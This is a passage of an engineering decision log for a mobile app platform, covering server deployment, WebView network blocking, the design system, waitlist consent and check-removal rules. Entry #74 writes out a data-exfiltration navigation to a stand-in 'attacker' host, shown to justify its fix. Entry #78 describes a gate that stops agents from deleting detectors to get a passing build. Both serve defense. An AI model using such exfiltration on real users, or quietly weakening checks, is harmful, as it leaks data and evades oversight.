- **An acknowledgement comes first.** "Use your own server" opens the launcher's confirm sheet: that
  server gets everything Whim sends, whoever runs it decides what it keeps, and Whim's privacy
  policy doesn't cover it. Confirming records a once-per-install acknowledgement
  (`whim.server-ack:v1`). Until then a saved address stays unread, so one saved by an earlier build
  doesn't silently take effect. "Use Whim's server" clears the address and keeps the
  acknowledgement.
- **Plain http only for local addresses, enforced by the app.** `http://` is accepted only for a
  loopback or private-range IP literal (loopback, RFC 1918, link-local, IPv6 unique-local,
  carrier-grade NAT), `localhost`, a `.local` name or a single-label host that isn't numeric;
  anything else needs `https://` and is refused before it is saved. Android can't name an
  arbitrary LAN IP in its network config, so every build type's config permits cleartext at its
  base and this rule is the guard. The sandbox's CSP
  keeps mini-app bundles off the network whatever that setting is. iOS ATS is unchanged.
- **Policy text, not a manifest role.** Whim neither receives nor shares what goes to a user's own
  server, so the disclosure manifest and `AI_CONSENT_VERSION` don't change and nobody re-consents.
  The privacy policy (English and French) gains "If you point Whim at your own server".
- **Store review gets told, not surprised.** The review notes disclose the feature and argue 4.7:
  the default is Whim's server, and any server's output runs in the same sandbox.

### 71. Production moves from the VM to Cloud Run, scaled to zero `[DECIDED — owner, 2026-10-07; supersedes the VM half of public-server D17]`

The VM (an e2-standard-2, two 20 GB disks, a static IP and daily snapshots) cost about $2.50 a day
with no users. The owner chose zero idle cost over durable state and a host-level egress firewall.
The server image is unchanged. The runbook is `docs/deploy.md`, section "Cloud Run".

- **Two services.** `whim-server` runs the existing image on Cloud Run gen2, at most one instance.
  `whim-site` is Caddy with the rendered pages baked in. Domain mappings serve both hostnames.
- **Chromium's sandbox works on gen2.** The boot self-test passes there with no seccomp profile or
  `SYS_CHROOT` grant. One launch in ten crashes. Boot refuses without the sandbox, so the
  platform retries on a new instance. `--no-sandbox` stays forbidden.
- **No durable state.** The usage ledger, reports and waitlist live in instance memory and reset
  with it, and so do the daily ceilings. The OpenRouter key's provider-side credit limit is the
  only spend bound that survives a restart. Persistent storage (Firestore, or SQLite on a volume)
  is the step to take before real users arrive.
- **What the move gave up:** the VM's iptables egress firewall, the metadata-server block for the
  server process, and the Docker-log-id alert filters. The in-process egress lock on the synthetic
  run is unaffected.

### 72. Cloud Run compute runs in us-east4; data stays in Montreal `[DECIDED — 2026-10-07; amends #71]`

Cloud Run refuses custom-domain mappings in `northamerica-northeast1` (`501 … not allowed`). The free
alternatives were the nearest region that supports mappings, or a global external load balancer at
about $18 a month. The owner's constraint is no idle spend, so the load balancer was ruled out.

- `whim-server` and `whim-site` run in `us-east4` (Virginia), under `WHIM_RUN_REGION` in
  `deploy/defaults.env`. Artifact Registry, Cloud Build, Firestore and logs stay in `WHIM_GCP_REGION`.
- The privacy policy's Google Cloud row reads "Canada (Montreal) and the United States (Virginia)" in
  en, fr and ko. The policy already said information is handled in Canada and the United States. This
  is a provider-table value, not a manifest change, so nobody re-consents.
- Every image pull and every Firestore call crosses regions (about 15 ms). That cost is accepted.

### 73. Server stores move to Firestore on Cloud Run `[DECIDED — openspec: durable-server-stores; amends #71's "No durable state"]`

On Cloud Run (#71) the usage ledger, reports, beta waitlist and daily ceilings lived in instance
memory and reset on every restart, so the provider's credit limit was the only spend bound that
outlived an instance. Every server store now has a second backend, selected by
`WHIM_STORE_BACKEND` (`sqlite`, the default, or `firestore`; database `WHIM_FIRESTORE_DATABASE`,
default `(default)`). `deploy/cloudrun/deploy.sh` deploys with `firestore`. The runbook is
`docs/deploy.md`, section "Firestore stores".

- **One contract, two backends.** Both pass the same store conformance suite. The Firestore run
  (`npm run stores:firestore:test`: the emulator from pinned firebase-tools 15.32.1, Java 21, a
  `demo-` project) is a gate-full and CI step.
- **Admission counters are per kind.** A device's counter is `admission/{day}:{kind}:{device}`;
  the global counter is `admission/{day}:global:{kind}`, and a ceiling across several kinds sums
  them inside the admitting transaction. This corrects design D2, which named one counter per
  sorted kind set: that form disagrees with SQLite's `kind IN (...)` once one kind is checked under
  two different sets. The transaction reads every summed counter, so two requests cannot both take
  the last unit.
- **Hot documents.** Each kind's global counter is one document, under Firestore's per-document
  write-rate limit. `admit`, `refund` and each chunk of a device delete retry their transaction up
  to 25 times; every other transaction keeps the SDK default of 5. Load-test before launch traffic.
- **Indexes are checked statically.** The emulator does not enforce composite indexes in Native
  mode (`--require_indexes` is Datastore-mode only). `server/test/firestore-index-coverage.ts`
  records each query the conformance run sends and fails when one needs an entry
  `deploy/firestore/indexes.json` lacks. `deploy.sh` creates the missing indexes before deploying
  the server and never touches existing ones. A query no conformance case sends is unchecked, and
  would first fail in production.
- **Boot.** The server probes the database with `listCollections()`, bounded at 10 s, and logs
  `stores opened` with `{ storeBackend, database }`.
- **Operators work from a laptop.** `whim-admin` and `whim-waitlist` reach Firestore through the
  owner's Application Default Credentials. No HTTP admin route: it would be new attack surface,
  and the database's IAM already is the access control. `whim-admin import-sqlite` carries the VM's
  last data (backed up 2026-10-07) into Firestore, before the first Firestore deploy. It never
  overwrites a document: an existing one that differs is kept as found (a waitlist row's
  `createdAt` becomes the earlier of the two), and a live `usage` document keeps its totals.
- **Retention runs without traffic.** The in-process purges run only at boot and hourly inside a
  live instance, and a scaled-to-zero service usually has none. An hourly Cloud Scheduler job runs
  the Cloud Run Job `whim-purge` (`whim-admin purge`: the server's four purges at the same
  cut-offs), which `deploy.sh` creates or updates on every Firestore deploy. A `--tag` deploy
  updates only the job's environment and secret and leaves its image (an older one may lack
  `whim-admin purge`); with no job it creates none and warns that retention is not enforced. No
  HTTP route, for the same reason as above. A record can outlive its keep period by up to an hour
  (up to a UTC day plus an hour for the ledger and idle usage, which are cut on whole UTC days). A
  failing run prints one structured `{"severity":"ERROR","message":"purge failed",…}` line, since
  Cloud Run records plain text at DEFAULT severity; the alert "Whim: purge job failed"
  (`deploy/monitoring/policy-purge-failed.json`, which every plain Firestore deploy creates or
  updates by fingerprint) emails on it.
- **Deletion is weaker than SQLite's.** `secure_delete` overwrote purged pages; a deleted Firestore
  document leaves Google's storage on Google's deletion timeline, and with PITR off old versions
  are kept for 1 hour. The published keep periods are about our retention, which the purge job
  above enforces.
- **Not done:** more than one instance (`--max-instances` stays 1), TTL policies, PITR, backups.
  Rollback is a deploy with `WHIM_STORE_BACKEND=sqlite`, back to instance-memory state; the
  Firestore data stays, and the `whim-purge` job keeps enforcing retention on it.

### 74. Mini-app WebViews refuse network loads natively; containment gains a fourth leg `[DECIDED — openspec: platform-release-readiness D17; closes the open item in docs/security/2026-09-14-webrtc-alias.md; makes #64's "no network access" true on device]`

A sandboxed `allow-scripts` frame may navigate its own browsing context, and none of the three web
legs (#35/#37) stops it: CSP has no directive for a frame navigating itself, the sandbox has no
token against it, and `location` can't be stripped without breaking the runtime. So
`location.href = 'http://attacker/?d=…'` (or a meta refresh, or an anchor click) sends one GET with
whatever the app read. Mini-apps never need the network (generation, probes and reports use RN
networking in native code), so the WebView itself refuses every network load.

- **Android:** `NetworkDeniedWebViewManager` subclasses `RNCWebViewManager` and sets
  `settings.blockNetworkLoads = true` in `createViewInstance`, before any prop loads a source;
  `MainApplication` swaps it in for the one autolinked package and refuses to start otherwise.
  Chromium turns the setting into cache-only loads for navigations, subresources, fetch/XHR,
  beacons and prefetches. It does not reach WebSocket, WebTransport or WebRTC, which keep CSP and
  neutralization.
- **iOS:** `WhimWebViewNetworkDeny.m` swaps `-[WKWebView initWithFrame:configuration:]` in `+load`
  and attaches a compiled `WKContentRuleList` blocking `^https?:` and `^wss?:` for every frame of
  every `WKWebView` in the process. WebRTC stays with neutralization.
- **Fail closed.** If the rule list isn't compiled (not yet, failed, file missing), the iOS web view
  starts with page JavaScript off, so the launch ends on the app error surface and Retry works once
  it compiles. On Android a WebView package change that breaks the subclass fails the build or the
  startup check.
- **Proof.** `src/host/NetworkDenyProbeScreen.tsx` plus `node scripts/netdeny/run.mjs canary`: before
  the fix every navigation variant leaked on the emulator and the simulator; after it the canary
  counts zero HTTP hits and zero TLS connections (Android API 36 / WebView 151 on 2026-09-15, iOS 27
  simulator on 2026-09-19), and removing only the deny brings the leak back.
  `checks/test/release/native-network-deny.suite.ts` locks the wiring in the gate. Desktop Chromium
  and WebKit can't exercise this leg, so the device probe is its verdict. Physical-device runs and a
  DNS capture are still open (#37, #38).
- **Rejected:** `onShouldStartLoadWithRequest` (Android allows the load when JS doesn't answer in
  250 ms, unproven for subframes, and every mount must remember it); a patch-package prop (new
  dependency, codegen edit in `node_modules`, re-derived on every upgrade); a post-mount native
  module (races the first load); `limitsNavigationsToAppBoundDomains` (an allowlist that also
  restricts the bridge's script injection, iOS only); a dead proxy via
  `WKWebsiteDataStore.proxyConfigurations` (iOS 17+, still opens a connection).

### 75. One design system for the shell and every app: ember, ten cool tints, system type, real motion `[DECIDED — owner-ruled design record 2026-10-09 (Phases A–C1, critique 27 ACCEPT / 6 PARTIAL / 0 REJECT); openspec: design-system-v1; owner checks (task 24.7) PASS 2026-10-31, no token adjustments]`

**Decided.** `docs/design/system.md` is the design system for the launcher and for every generated app,
built from one token module (`src/design/tokens.ts`) that the RN shell, the SDK theme and the runtime page
read and that the mockup token block and `system.md`'s tables are checked against. The record that argued it
(`docs/design/system-v1/00`–`06`) was folded into `system.md`; `system-v1/07-critique-response.md` keeps the
critique verdicts and `system-v1/palette-check.py` the palette proof. Pre-users, so the change is allowed to
be bold.

**Philosophy.** A warm light in a quiet workshop. Eight principles, earlier wins: apps first; hue says who
(ember = Whim at work, an app's cool tint = that app, ink = you and the system, red/amber/green = status, and
a fill only ever means `primary`); everything comes from somewhere; honest light (the ember moves only with
the stream); the finger never waits; native by default; one name per thing; forgiving (undo over "are you
sure"). Two signatures: the person's quoted words as the hero of every making screen, and the ember as an
ambient light while real work streams.

**Reversals and amendments (old → new).**
- #59 "two systems, not one" → one system, two renderers (RN shell, DOM SDK).
- #59 Instrument Sans / IBM Plex Mono / Newsreader → system fonts (SF Pro, Roboto, `system-ui`); the bundled
  TTFs go. Apps could never load them (`font-src 'none'`) and the iOS shell never bundled them.
- #59 ink-violet accent → ember for Whim, the app's tint for apps, ink for the system.
- #59 mono uppercase eyebrows and six-class Whim Syntax on mono/serif/brown → sentence-case `footnote`
  headers and simplified marks (`yours` italic in quotes, `measure` tabular figures, `state` only
  ready/failed, `hedge` `text-2`); the Highlighting switch is removed.
- #59 D4 free hex `tileColor` with exact-match reserved hues → ten named cool tints (slate, stone, ocean,
  blue, indigo, violet, purple, orchid, berry, rose), an alias map, a deterministic fallback, host assignment.
- #62 one fixed light palette as a module constant → light and dark from the phone's setting, read through
  one scheme hook over two constants; still no picker, no theme prop, no context.
- Handoff README "yours is brown" → the person's words italic in quotes, `text`, `title3` as the hero.
- Animation research §8.1 "the build screen stays still" → the making page carries the ember, whose glow
  follows the stream.
- **[RESOLVED by the owner 2026-10-09 — supersedes the reversal below: "Make a copy" asks "Copy the data, or start fresh?"; both give the copy its own storage-engine appId (never shared — sharing between two apps causes problems); "Copy the data" is a one-time copy into the new appId (change `copy-app-data`). Storage groups stay only for rewind continuations.]** ~~#52 D2 "explicit Fork asks share-or-fresh" → "Make a copy" happens at once and the copy starts fresh: its
  own storage-engine appId, the unshared fork #43b D8 described and #52 keeps as its default. Storage groups
  stay for rewind continuations (#53 D5, `shareData: true`, never asked). The share sheet's copy is removed.
- #67 kept over running apps (no edge swipe over the WebView; the orb is the guaranteed exit), amended for
  shell screens: Settings, Advanced, AI features, History and Report move to `react-native-screens`' native
  stack, so the OS gives them edge, content-area and predictive back. D3's reasons (WebView pan,
  PanResponder fighting scroll views) don't apply to a UINavigationController or Fragment stack. The exit
  table (#67 D8) stays the gate.
- Kept: #13 tokens not values; #41 append-only registry (no syscall added or changed); #43 `cues.haptic`
  manifest-gated; #45 theme is inert data on the init frame; #42 the orb is draggable and examples stay
  labelled; "no name, no face" for Whim's mark.

**Icons and tints.** One vendored Lucide subset (`lucide-static@0.460.0`, ISC) as path data: 147 glyphs the
generator may name for a tile or `Icon`, a small chrome set the components draw, and `circle` for fallback,
drawn with `react-native-svg` in the shell and inline `<svg>` in apps (no CSP change). Both tint and glyph are
closed and forgiving: aliases resolve common and legacy names with a build diagnostic, unknown names fall
back deterministically (tint by hash of the app id; glyph by a keyword table, then `circle`), never a build
failure or a repair turn. The model ranks up to three tints; the host assigns the first one no installed app
uses, a copy takes the farthest least-used tint, installed hex colours map to the nearest tint by ΔE2000, and
"Customize tile" stores a host-side override. Every tint is ≥ 20 ΔE2000 from every status form and ember
(≥ 10 under deutan/protan/tritan simulation), so no tile reads as a status or as Whim. Options weighed and
rejected: monograms (no meaning, collisions), LLM-drawn SVG, generated raster icons, emoji or photos.

**Motion stack.** Shell: `react-native-reanimated@4.6.0` + `react-native-worklets@0.12.2` pinned exact,
Gesture Handler, SVG, `react-native-screens`' native stack, `react-native-keyboard-controller`; RN
`Animated`/`LayoutAnimation` retired from `src/host/` behind a static check. Six named springs in physics mode
(`instant`, `snappy`, `smooth`, `fling`, `morph`, `spark`). Apps: the same springs sampled into CSS `linear()`
(gated by `CSS.supports`, cubic-bezier fallback for the iOS 15.1 floor), WAAPI for fire-and-forget motion and
a small rAF spring for anything retargetable. Reduce Motion follows the OS only. No Lottie, Rive, Skia or blur.

**SDK surface (nothing removed).** Added: `Icon`, `Stepper`, `DateInput`, `Picker`, `toast()`, `Screen`
`title`/`action`, `icon` on `Button`/`ListItem`/`EmptyState`, `ProgressBar` `variant: 'ring'` and `label`,
`defineApp` `tint`/`icon`, `List` `items`/`keyBy`/`renderItem` (keyed list motion; children-style lists stay
static). Changed: `Text`/`Icon` `color` narrowed to readable roles, `Row` defaults to centre/start, every size,
colour, radius and motion. Deprecated but working: `Heading`, `Button`/`Card` `radius`, `defineApp`
`tileColor`. SDK controls emit no haptics. `fixtures/style-gallery.app.tsx` must show every component and
variant, always.

**Bridge, theme-frame and haptics surfaces.** (1) The theme init frame gains `scheme`, `tint`, `fontScale`
(0.85–2.0), `reduceMotion`, `increaseContrast`, `platform` and the roles `sheet`, `sheet-group`, `thumb`:
inert, sanitised field by field, read once at mount, applied at the next open; no new message kind, no CSP
change. (2) The runtime page drops `maximum-scale=1` and sets `color-scheme: light dark`. (3) The opening
morph waits for the loader's existing `paint` frame, which is already posted after first paint (double rAF);
no `firstPaint` field is added. The outer page stamps the host generation onto the forwarded `paint` as it
does for nav-depth, and the host takes it as the opening signal only for the current bind (cap 600 ms); a
forged or stale paint can only release the morph early. (4) `cues.haptic` keeps its syscall, gate and closed
set, plays through a new `WhimHaptics` TurboModule instead of RN `Vibration`, and is capped host-side at 10/s
with a burst of 3 (extra calls dropped). Withdrawn, no frame added: live theme updates, scroll direction,
ungated UI haptics, a root-close request for edge swipe, modal-open and input-focus reports.

**Deferred.** A host-owned edge-swipe close over a running app (post-v1 spike with device acceptance, #67
untouched until it passes); a live preview on Ready (it would run the app's code before the person opens it);
live tiles (need background execution and a new app-to-host channel); blur/glass (level 3 only, later);
server-sent live time percentiles.

### 76. Server ops on Cloud Run: exact credit, metered line checks, launch retry, alerts and smoke `[DECIDED — openspec: server-ops-hardening; product-owner rulings 2026-10-09; amends #71 and #73]`

Cloud Run with Firestore (#71–#73) left credit at-least-once, the classifier unmetered for
generations waiting in line, one boot in ten lost to a Chromium crash, the alerts on the VM's log id
and no check after a deploy. The runbook is `docs/deploy.md`, "Cloud Run".

- **Credit is exactly once (#145).** The SDK re-sends a commit whose reply was lost, so a plain
  increment could count twice. `FirestoreUsageStore.credit` runs in a transaction that reads and
  creates `creditMarks/{id}`, an id minted once per call: a replay sees its own marker and writes
  nothing, `admit`'s `admissionId` pattern. Markers hold only `{ utcDay }` and the ledger purge
  deletes those before the previous UTC day. Rejected: accepting double credit (the usage report
  sizes credit from it), a create-or-`ALREADY_EXISTS` batch (a second idempotency pattern), a flag
  on the request row (credit call sites have no request id).
- **A check in line is a metered row (#120, ruling 3).** A generation that finds every slot busy
  admits a `policy-check` row (`<request id>:policy-check`) against 30 per device and 800 per UTC
  day before its classifier call, then settles it with the check's tokens and cost, never refunded.
  Fresh device ids beat the per-device limit; the global one caps classifier spend at about $0.40 a
  day. A refusal in line also settles a non-refunded `generate` row `refused` / `content_policy`, so
  it costs a generation unit as on a free slot; the usage summary counts that refusal once.
  The classifier itself gets a second attempt inside the unchanged 10 s deadline (#119).
- **Chromium launch is retried, never weakened (#139).** Boot and every relaunch make up to 3
  launch attempts, 500 ms apart, with byte-identical options, sandbox on; then boot exits as before.
  Boot logs `boot host` (CPU model, `pku`/`ospke`, kernel) for the open root cause. Rejected:
  dropping `--cpu-boost` (unmeasured, needs throwaway deploys), `--no-sandbox` (forbidden), a
  startup probe (does not stop the crash).
- **Every deploy is checked and alerted on (#138, #146).** All log filters select the `whim-server`
  revision's stdout; the VM variants are not kept. A plain deploy applies all of
  `deploy/monitoring/` and needs `WHIM_ALERT_EMAIL`. `deploy/cloudrun/smoke.sh` ends every deploy
  mode and sends the one sanctioned production write, a `POST /v1/clarify` from device
  `5e0ce000-0000-4000-8000-00000000c1a1`, on rollbacks too (ruling 2); `--no-live` writes nothing.
  The server deploys with `--cpu-throttling` (request-based billing), so the uptime check's warm
  instance costs nothing idle, and the smoke fails without it (ruling 4).
- **Admission load test (#143).** Emulator by default; a capped (≤ 50,000 operations) throwaway
  `whim-loadtest-*` database on request, deleted on exit. 2026-10-09 run: admission exact in every
  burst, but the shared clarify/rewrite ceiling contends (100-burst p50 28 s, p99 40 s); sharding it
  is #154.
- **Out: re-measuring the generation caps on Cloud Run (#134).** That needs a real gen2 instance
  under replay load, and an amd64 container on Apple silicon gives meaningless CPU numbers. The caps
  (3 / 2) stay the VM's, unmeasured on Cloud Run, until the owner approves the cost.

### 77. Beta waitlist news needs express consent; withdrawal and removal stick `[DECIDED — openspec: waitlist-hardening; product-owner rulings 1–8, 2026-10-09; closes #109–#114]`

The `/beta` page asked people to tick a box to *refuse* news. Under CASL an unticked opt-out box is
silence, not express consent, so none of the 5 people on the list had consented; and any website
could re-post an address to clear its opt-out or re-add a removed person. The runbook is
`docs/deploy.md`, Operating → Beta waitlist.

- **Express opt-in (ruling 1).** An unticked "Email me news about Whim" box (`updates_opt_in`,
  notice `beta-2`); each row records consent, its time and its wording. The 5 rows migrate as no
  consent (`whim-admin migrate-waitlist`: dry run by default, idempotent, verified, no address
  printed). Invitations stay allowed: they answer the person's own request (SOR/2013-221, s. 3(b)).
  News goes only to `--updates-ok`. Rejected: an opt-out under a 6-month implied-consent window (a
  free signup is a weak "business relationship", and the consent expires).
- **Withdrawal is sticky (ruling 4).** An unticked re-signup or an operator `updates … off`
  withdraws for good; only `updates … on` after a written request restores consent. Without a
  confirmation email the form can't prove the address owner ticked the box.
- **Removal leaves a keyed fingerprint (rulings 2, 5, 7, 8).** `remove` keeps an HMAC-SHA-256 of the
  address under `WHIM_WAITLIST_FINGERPRINT_KEY` (Secret Manager `whim-waitlist-fingerprint-key`,
  free tier), so a later signup stores nothing; database access alone can't confirm a guessed
  address. Production boot, the purge job and laptop Firestore commands refuse to start without the
  key. Fingerprints are deleted 730 days after removal, the published waitlist maximum; `restore`
  lifts one on written request. The row's doc id stays unkeyed. Nobody had asked to leave before,
  so the migration blocks no address. Rejected: an unkeyed SHA-256 (design D3's draft), a block for
  as long as the list runs (would lengthen a published keep-period).
- **Cross-site posts are refused.** A signup whose `Origin` is present and not the pages origin
  (`null` included) is refused; no `Origin` is accepted. The pages host sends
  `Referrer-Policy: strict-origin-when-cross-origin`.
- **Website categories leave app consent (#110).** Disclosure categories declare `surface`
  (`app` | `website`); app practices hold only `app` ones, and a surface change on a released
  version fails the release check. `AI_CONSENT_VERSION` is unchanged.
- **Smaller drift (#111–#114).** The spec states the code's email rule, the CSV export neutralises
  formulas, profiles can't set any `_LIMIT_` key, the site publishes only allowlisted assets, and the
  Google Cloud and Zoho provider rows cover the website and the beta emails.
- **Out: double opt-in.** A confirmation email needs an outbound mail service and SPF/DKIM DNS
  records, which this change's no-DNS, no-spend scope excludes; a third party can still type
  someone's address on our page. The first email anyone gets is a solicited invitation saying how
  to leave. Also deferred: dropping the `updatesOptOut` rollback shadow.

### 78. Removing a check needs a `Check-removal` trailer; adding one needs nothing `[DECIDED — owner direction on #159, 2026-10-09; harness change, no openspec]`

Putting `checks/` in the gate's `CONFIG_SET` would force a human edit for every new check. Leaving it
out lets an agent delete or loosen a detector to reach green with nobody seeing it. The gate now has
a step, `scripts/removal-ratchet.mjs`, that compares verification code against the base
(`GATE_BASE`, else the merge-base with `main`) and fails on a deleted file or a drop in a file's
assertion-call count or test-declaration count. A commit that touches the file and carries a
`Check-removal: <reason>` trailer lets it through; the orchestrator lists those at merge
and accepts or rejects each. Full mechanism: `docs/harness.md` §4.3.

- **Epoch (#169).** The check does not apply to history from before it existed. A base (pinned or
  merge-base) that is a strict ancestor of the parent of the first commit on the gated first-parent
  line that added the script is replaced by that parent, with one printed line; a later base is used
  unchanged, and with no such commit there is no clamp. First-parent keeps a back-dated re-add from
  moving the epoch. The removals already on the staging branch can't get a trailer without
  rewriting history.
- **Counts, not lines.** A raw line diff flags a reword that keeps the assertion. The script parses
  (TypeScript's parser, a small shell scanner), so comments and strings are ignored and
  commenting an assertion out is a removal. The vocabulary is one table in the script.
- **Calibration.** Over the last 40 first-parent merges of `integration/beta-2` (tip 71bd7a6d), 6 failed and none
  was a reword: each deleted a suite for a retired screen or replaced tests when a screen was
  rewritten (design-system-v1). Those are the removals the trailer exists to record.
- **Known gaps.** Cases removed from a table that one loop asserts over, a weakened expectation,
  unreachable code around an assertion, an assertion moved to another file, a `testXxx()` call
  dropped from `checks/test/acceptance.ts`, a `case_*` left out of a shell dispatch, and the
  detectors in `checks/` outside `test/` (deletion only). Rejected for now: counting
  `ctx.report(...)`-style emissions in the detectors, because they have no single form
  (`report(...)`, `errors.push(...)`, `ctx.report(...)`).
- **Rejected.** `checks/` in `CONFIG_SET` (a human edit per new test); a per-line `Check-removal`
  marker in the source (an agent can write it itself, and it hides the removal in a diff).

### 79. The synthetic run serves its page as an opaque-origin document `[DECIDED — openspec: synthrun-reach D1; fixes #166]`

Since 2026-09-22 the run page was served from `https://synthrun.invalid`, and the runtime's syscall
marshaller drops any reply whose parent origin is not `null`. No generated app had received a
storage result in a synthetic run since then: lists stayed empty and save-then-navigate never
navigated. The route that serves the page now adds `Content-Security-Policy: sandbox allow-scripts`,
so the document has an opaque origin, as it does in a device WebView.

- **Why a header.** It changes delivery only. Policies intersect, so nothing the page's own CSP
  allowed is widened, and the page bytes and both binding guards are untouched.
- **Rejected.** Relaxing the origin test in `syscall.js` (it is the production runtime and correct
  on a device); `file://` delivery (the in-memory route is one of the three egress layers); a
  `data:` URL (it bypasses the route that counts and refuses requests).
- **Test consequence.** An opaque origin cannot register a service worker at all, so the isolation
  suite asserts the refusal (`SecurityError` in the outer page and in the candidate's realm) with a
  real-origin positive control, in place of counting an aborted worker-script fetch.

### 80. `unreachable_screen` is raised only for a screen no navigate call names `[DECIDED — openspec: synthrun-reach D6; fixes #162]`

The warning says a screen was never reached by navigation and tells the model to add a path to it.
In the flowbench evidence that was false 12 times out of 12: every flagged screen had a navigate
call, and 7 of 7 warnings-only repair turns changed nothing. The sweep now raises the warning only
for a screen that no `navigate` call in the source names, a real orphan that one repair turn can
fix. A screen the app does navigate to but the sweep could not reach is cold-mounted as before and
listed in `RunReport.screens.coldMounted` with no diagnostic, so it never costs a repair.

- **How "names it" is decided.** A text scan for a `navigate(` call whose first argument is the
  screen name as a string literal, with the method names from `checks/contract.ts`. The static
  check already rejects non-literal targets. A navigate call in a comment fools the scan toward no
  repair, which costs nothing.
- **Rejected.** A kind filter in the machine (an orphan would never be repaired); downgrading the
  warning (two severities only, and the zero-warning steady state of #19 would be lost); leaving
  routing alone (screens gated by chained state would still cost a turn that cannot fix them).
- **Unchanged.** The machine's warnings policy; a gated screen that throws on render is still an error.

### 81. A launch takes its record from the version it runs `[DECIDED — openspec: design-system-v1 chain-20e/20f; supersedes #53 D7's schemaJson]`

Since History can use any version, Undo it, and copy from it, the app list's record and the code
the store makes active could disagree: an Undo after leaving History, an Undo still running when
History was left, or a record write that failed after the store moved. The bridge gates by the
record the realm is launched with (#41), so such a split ran one version's code with another's
grants: storage it never declared, cues it did declare refused.

- **Each version keeps its own manifest and schema.** `StoreAccess` saves `manifest.json` (without
  the host's tile colour) and, when declared, `schema.json` beside every bundle, derived from the
  record the version was built with and nothing else. #53 D7's caller-supplied `schemaJson` is gone.
- **The launch derives the record.** `StoreAccess.activeLaunch` reads the active version's code and
  its manifest and schema in one per-repo section; the host's fields (app id, name, tile) come from
  the app list. The app list's record is a copy: a launch that finds it different writes the
  derived one back, and a failed copy write never fails a switch that has happened.
- **A version is parsed before anything moves.** Use this version, Undo and Make a copy read the
  target version first, so a damaged one is refused with the app where it was.
- **Storage stays the accumulated union** (#38/#40). An older version opens its store as an older
  subset; the fields a later one added stay, unused, until a version that names them runs again.
- **The burned-ID floor counts every saved version.** A change request's `appliedSchema` adds, as
  retired columns, the fields any saved version of the apps sharing that store declares in a
  collection the store already holds. The floor, the checker's type rule and identity continuity
  then treat a never-opened later version's ids as burned but not required. No wire change.
- **Known limitations (pre-release, accepted).** A version saved before versions kept their
  manifest runs with the record the app holds now. A collection only a never-opened version
  declares adds no floor (collection ids have none), so a later change can reuse its id.
- **Rejected.** Keeping the app list's record authoritative and repairing it on every write path
  (each path is another chance to split); a new wire field for declared schemas (the checker would
  need a second baseline, and the retired column already means "burned, type fixed, not required").

### 82. Declared fields travel beside the applied schema; a change is made from the active version `[DECIDED — openspec: design-system-v1 chain-20g; amends #81's floor bullet and its rejected wire field]`

#81 folded the fields a saved version declares, and the store does not hold, into `appliedSchema` as
retired columns. Retired also means "a column exists": `diffSchemas` reads a reuse of such an id as a
rollback across a tombstone and asks no default. A change from an older version that names a
never-opened version's `f2:int` without a default therefore passed the server, and the delivered
version refused to open on the device (`missing_default` against the real `_meta`). #81's own
rejected option was the right one.

- **`app.declaredFields`, an optional wire list of `{ collection, id, type }`.** `appliedSchema` holds
  only what the store holds. The checker builds its burned-id view from both (`burnedSchema`): the
  floor counts declared ids (the prompt states the same floor), a reuse with another type is a
  `type_change`, and the diff still runs against the store alone, so a reuse needs a default. Identity
  continuity ignores them. Collections the store lacks are included, which narrows #81's collection
  limitation to collection ids themselves.
- **Backward compatible.** `GenerateRequest.app` is a non-strict zod object in every deployed build, so
  an older server strips the field and checks against the true store: it keeps the missing-default
  repair and lacks only the type rule for never-opened ids (the pre-#81 behaviour).
- **A change is made from the active version, read with its record.** `StoreAccess.activeEdit` reads
  the active version's source, words and the record it runs with in one per-repo section, as
  `activeLaunch` does; the caller's copy of the record is never sent. Not the version a running realm
  may still show: delivery builds on the active version, and a running app lags it only when a change
  landed unreloaded, which editing the shown code would drop from the app's line.
- **History's Undo is the shell's** (`VersionSwitches`, as `PurgeWindows` owns a delete's): it runs
  after History is gone, Home and History follow it, it shows for the Undo window, and a newer switch of
  the app drops an older switch's Undo.
- **Each saved version's schema is read once per process** (versions are immutable). Reading only
  `manifest.json`/`schema.json` needs a version-store read verb that does not exist yet.

**Amendment (chain-20h, 2026-10-20).**

- **`declaredFields` is validated at the wire.** Each `collection`/`id` matches the engine's
  `BURNED_ID_RE` and each `type` is one of its `FIELD_TYPES`, both imported by the contract from the
  engine's dependency-free `contract.ts` (no engine code reaches the server bundle, no zod reaches
  Metro). The list is capped at 512: it holds only never-created fields of unopened or rolled-back
  versions, deduplicated, so a real history stays far below it. Anything else is one `400
  invalid_request` before admission. `burnedSchema` uses keyed lookups, linear in the request.
- **A crash behind the current version leads with Reload.** A change is made from the active version,
  so a fix request from a launch behind it would send the active code with the older code's error. Such
  a launch (a change landed unreloaded, or an Undo moved the app after it opened) shows "a newer
  version is ready" with Reload and Back only; the fix is offered once Reload runs the current version.
  *Rejected:* sending the request without the error (it describes nothing the person saw), or with it
  (it blames the active code for an error it never raised).
- **A change on a copy that starts fresh (2026-12-31).** The request sends what the base version makes of an empty store as the applied schema and, as declared fields, only what
  older versions of that line add: nothing else can ever open that store.
- **A failed switch does not cost an older Undo.** An Undo whose newer switch is still running waits
  for it; it is dropped only if that switch lands.

**Owner direction (2026-11-07, not built).** A change sent from an app running an older version should not
silently edit the active version. Before the request goes out, an intermediate screen says the person is on
an older version and offers both paths: switch to the newest version and ask for the change there, or make a
copy (fork) from the version on screen and apply the change to that copy. Both are legitimate outcomes, so the
person chooses. Until this is built, the rule above stands (a change is made from the active version).
Building it needs fork-from-shown-version delivery: the copy and its first change have to land together.


### 83. The legacy `tileColor` read path is removed; a tint-less record shows its fallback tint `[DECIDED — PO ruling 24 under the owner's delegation, 2026-10-30; openspec: design-system-v1 tileColor-removal piece; supersedes #75's nearest-tint mapping of installed hex colours]`

The host no longer maps a stored or wire `tileColor` to the nearest tint (`nearestTint` is deleted). Pre-release there
are no installed tester builds, and the generator stopped emitting `tileColor` in design-system-v1 chain 23. `defineApp`
still accepts `tileColor` as an ignored, deprecated type, so no vc-sdk export is removed and older sources compile.
The checker no longer extracts it. A record with no declared or stored tint shows its app id's fallback tint.

### 84. `copy-app-data` built: "Copy the data" is a verified one-time snapshot into the copy's own store `[BUILT — openspec: copy-app-data; product-owner rulings 1–6, 2026-10-09; realizes #75's RESOLVED copy bullet; narrows #52 to rewind continuations]`

"Make a copy" (tile menu) and "Make a copy from here" (History) ask "Copy the data, or start fresh?" through one
`CopyQuestionSheet`. Either answer gives the copy its own storage-engine appId; no answer shares data.

- **Snapshot.** `copyStore` (`storage-engine/copy.ts`, the only `VACUUM` in `src/`) runs `VACUUM INTO` of the store the
  original resolves to (`engineAppId`: a legacy shared copy's group store) into `<copyId>.db`, then verifies it
